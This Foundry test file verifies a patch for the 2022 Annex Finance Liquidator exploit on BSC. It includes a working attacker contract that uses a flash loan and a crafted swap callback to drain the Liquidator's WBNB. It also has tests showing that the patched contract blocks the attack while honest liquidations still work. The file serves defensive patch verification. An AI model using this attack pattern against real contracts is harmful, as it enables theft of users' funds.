// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";
import "./../interface.sol";

// Patch verification for the Annex Finance Liquidator (BSC, Nov 2022).
//
// The fix (patch/fix.diff): pancakeCall() also requires `sender == address(this)`, so the
// flash-swap callback only runs for swaps the Liquidator itself started in liquidate().
// The patched runtime in patch/runtime/<address>.hex is the patched source (patch/src/...)
// compiled with the on-chain contract's exact compiler settings; it is built by
// crypto-training's scripts/build-poc-patch.mjs and is the same code the EVM Playground
// runs in "Patched" mode.
//
// Run offline: _shared/run_poc.sh 2022-11-Annex_exp --match-path test/Annex_patch.sol -vv

address constant LIQUIDATOR = 0xe65E970F065643bA80E5822edfF483A1d75263E3;
address constant WBNB_ADDR = 0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c;
address constant DODO = 0xFeAFe253802b77456B4627F8c2306a9CeBb5d681;
Uni_Router_V2 constant ROUTER = Uni_Router_V2(0x10ED43C718714eb63d5aA57B78B54704E256024E);
IUniswapV2Factory constant FACTORY = IUniswapV2Factory(0xcA143Ce32Fe78f1f7019d7d551a6402fC5350c73);

interface IAnnexLiquidator {
    function liquidate(address borrower, address repayAToken, address seizeAToken, uint256 amount) external;
}

/// Throwaway ERC20 (same as the PoC's "Shit Coin").
contract PatchTestToken {
    uint256 public totalSupply;
    mapping(address => uint256) public balanceOf;
    mapping(address => mapping(address => uint256)) public allowance;
    uint8 public decimals = 18;

    function transfer(address to, uint256 amount) external returns (bool) {
        balanceOf[msg.sender] -= amount;
        balanceOf[to] += amount;
        return true;
    }

    function approve(address spender, uint256 amount) external returns (bool) {
        allowance[msg.sender][spender] = amount;
        return true;
    }

    function transferFrom(address from, address to, uint256 amount) external returns (bool) {
        allowance[from][msg.sender] -= amount;
        balanceOf[from] -= amount;
        balanceOf[to] += amount;
        return true;
    }

    function mint(address to, uint256 amount) external {
        balanceOf[to] += amount;
        totalSupply += amount;
    }
}

/// The DeFiHackLabs attack from test/Annex_exp.sol, moved into its own contract so it can
/// run against both versions. Same calls, same data, same stubs.
contract AnnexAttacker {
    IERC20 constant WBNB = IERC20(WBNB_ADDR);
    PatchTestToken token;
    address pair;

    function run() external {
        token = new PatchTestToken();
        token.mint(address(this), 10 * 1e18);
        DVM(DODO).flashLoan(8 * 1e18, 0, address(this), new bytes(1));
    }

    function DPPFlashLoanCall(address, uint256, uint256, bytes calldata) external {
        token.approve(address(ROUTER), type(uint256).max);
        WBNB.approve(address(ROUTER), type(uint256).max);
        ROUTER.addLiquidity(address(token), WBNB_ADDR, 8 * 1e18, 8 * 1e18, 0, 0, address(this), block.timestamp + 60);
        pair = FACTORY.getPair(address(token), WBNB_ADDR);
        uint256 wbnbAmount = WBNB.balanceOf(LIQUIDATOR);
        bytes memory data1 = abi.encode(address(this), address(this), address(this));
        if (Uni_Pair_V2(pair).token0() == WBNB_ADDR) {
            Uni_Pair_V2(pair).swap(wbnbAmount, 0, LIQUIDATOR, data1);
        } else {
            Uni_Pair_V2(pair).swap(0, wbnbAmount, LIQUIDATOR, data1);
        }
        Uni_Pair_V2(pair).approve(address(ROUTER), type(uint256).max);
        ROUTER.removeLiquidity(
            address(token), WBNB_ADDR, Uni_Pair_V2(pair).balanceOf(address(this)), 0, 0, address(this), block.timestamp + 60
        );
        WBNB.transferFrom(LIQUIDATOR, address(this), WBNB.balanceOf(LIQUIDATOR));
        WBNB.transfer(DODO, 8 * 1e18);
    }

    function liquidateBorrow(address, uint256, address) external returns (uint256) {
        return 0;
    }

    function balanceOf(address) external returns (uint256) {
        return 0;
    }

    function redeem(uint256) external returns (uint256) {
        return 0;
    }
}

/// Minimal Compound-style market for the honest-liquidation test: liquidateBorrow() takes the
/// repay amount from the liquidator and credits it seized aTokens worth repay * 1.08
/// (an 8% liquidation incentive); redeem() pays the underlying back 1:1.
contract MockAToken {
    PatchTestToken public immutable underlying;
    mapping(address => uint256) public balanceOf;

    constructor(PatchTestToken _underlying) {
        underlying = _underlying;
    }

    function liquidateBorrow(address, uint256 repayAmount, address) external returns (uint256) {
        underlying.transferFrom(msg.sender, address(this), repayAmount);
        balanceOf[msg.sender] += (repayAmount * 108) / 100;
        return 0;
    }

    function redeem(uint256 tokens) external returns (uint256) {
        balanceOf[msg.sender] -= tokens;
        underlying.transfer(msg.sender, tokens);
        return 0;
    }
}

contract AnnexPatchTest is Test {
    IERC20 constant WBNB = IERC20(WBNB_ADDR);
    string constant PATCHED_RUNTIME = "patch/runtime/0xe65e970f065643ba80e5822edff483a1d75263e3.hex";
    // The fork state already has code at this test contract's first CREATE address (the original
    // test hits CreateCollision there), so test contracts are deployed with CREATE2.
    bytes32 constant SALT = keccak256("annex-patch");

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 23_165_446);
        vm.label(LIQUIDATOR, "Liquidator");
        vm.label(WBNB_ADDR, "WBNB");
        vm.label(DODO, "DODO");
    }

    function _applyPatch() internal {
        vm.etch(LIQUIDATOR, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// Control: the unpatched Liquidator is drained (same attack, same fork block).
    function test_vulnerable_liquidatorDrained() public {
        uint256 liqBefore = WBNB.balanceOf(LIQUIDATOR);
        AnnexAttacker attacker = new AnnexAttacker{salt: SALT}();
        attacker.run();
        emit log_named_decimal_uint("vulnerable: Liquidator WBNB before", liqBefore, 18);
        emit log_named_decimal_uint("vulnerable: Liquidator WBNB after", WBNB.balanceOf(LIQUIDATOR), 18);
        emit log_named_decimal_uint("vulnerable: attacker WBNB profit", WBNB.balanceOf(address(attacker)), 18);
        assertEq(WBNB.balanceOf(LIQUIDATOR), 0, "vulnerable Liquidator should be emptied");
        assertGt(WBNB.balanceOf(address(attacker)), 7.2 ether, "attacker should take ~7.22 WBNB");
    }

    /// The patched Liquidator: the same attack reverts in the callback and nothing moves.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 liqBefore = WBNB.balanceOf(LIQUIDATOR);
        uint256 dodoBefore = WBNB.balanceOf(DODO);
        AnnexAttacker attacker = new AnnexAttacker{salt: SALT}();

        vm.expectRevert(bytes("Untrusted initiator"));
        attacker.run();

        emit log_named_decimal_uint("patched: Liquidator WBNB before", liqBefore, 18);
        emit log_named_decimal_uint("patched: Liquidator WBNB after", WBNB.balanceOf(LIQUIDATOR), 18);
        emit log_named_decimal_uint("patched: attacker WBNB", WBNB.balanceOf(address(attacker)), 18);
        assertEq(WBNB.balanceOf(LIQUIDATOR), liqBefore, "Liquidator keeps its WBNB");
        assertEq(WBNB.allowance(LIQUIDATOR, address(attacker)), 0, "no allowance granted to the attacker");
        assertEq(WBNB.balanceOf(address(attacker)), 0, "attacker gains nothing");
        assertEq(WBNB.balanceOf(DODO), dodoBefore, "DODO pool unchanged");
    }

    /// The patch keeps the bot working: a flash-swap liquidation started by liquidate()
    /// itself passes the new check, repays the pair and leaves the incentive in the Liquidator.
    function test_patched_selfInitiatedLiquidationStillWorks() public {
        _applyPatch();

        // A token/WBNB PancakeSwap pair with liquidity, and a market for that token.
        PatchTestToken token = new PatchTestToken{salt: SALT}();
        MockAToken aToken = new MockAToken{salt: SALT}(token);
        token.mint(address(this), 1_000 ether);
        vm.deal(address(this), 100 ether);
        (bool ok,) = WBNB_ADDR.call{value: 100 ether}("");
        assertTrue(ok, "wrap BNB");
        token.approve(address(ROUTER), type(uint256).max);
        WBNB.approve(address(ROUTER), type(uint256).max);
        ROUTER.addLiquidity(address(token), WBNB_ADDR, 1_000 ether, 100 ether, 0, 0, address(this), block.timestamp + 60);
        address pair = FACTORY.getPair(address(token), WBNB_ADDR);
        token.mint(address(aToken), 1_000 ether); // the market's cash, paid out on redeem

        uint256 liqWbnbBefore = WBNB.balanceOf(LIQUIDATOR);
        uint256 pairTokenBefore = token.balanceOf(pair);
        uint256 repay = 10 ether;

        // Anyone may trigger a liquidation; the Liquidator opens the flash swap itself.
        IAnnexLiquidator(LIQUIDATOR).liquidate(makeAddr("borrower"), address(aToken), address(aToken), repay);

        uint256 repaid = (repay * 1000) / 997 + 1;
        uint256 profit = (repay * 108) / 100 - repaid;
        emit log_named_decimal_uint("patched: liquidation profit kept by Liquidator (token)", token.balanceOf(LIQUIDATOR), 18);
        assertEq(token.balanceOf(pair), pairTokenBefore - repay + repaid, "pair repaid with fee");
        assertEq(token.balanceOf(LIQUIDATOR), profit, "incentive stays in the Liquidator");
        assertEq(aToken.balanceOf(LIQUIDATOR), 0, "seized aTokens redeemed");
        assertEq(WBNB.balanceOf(LIQUIDATOR), liqWbnbBefore, "Liquidator WBNB untouched");
    }
}
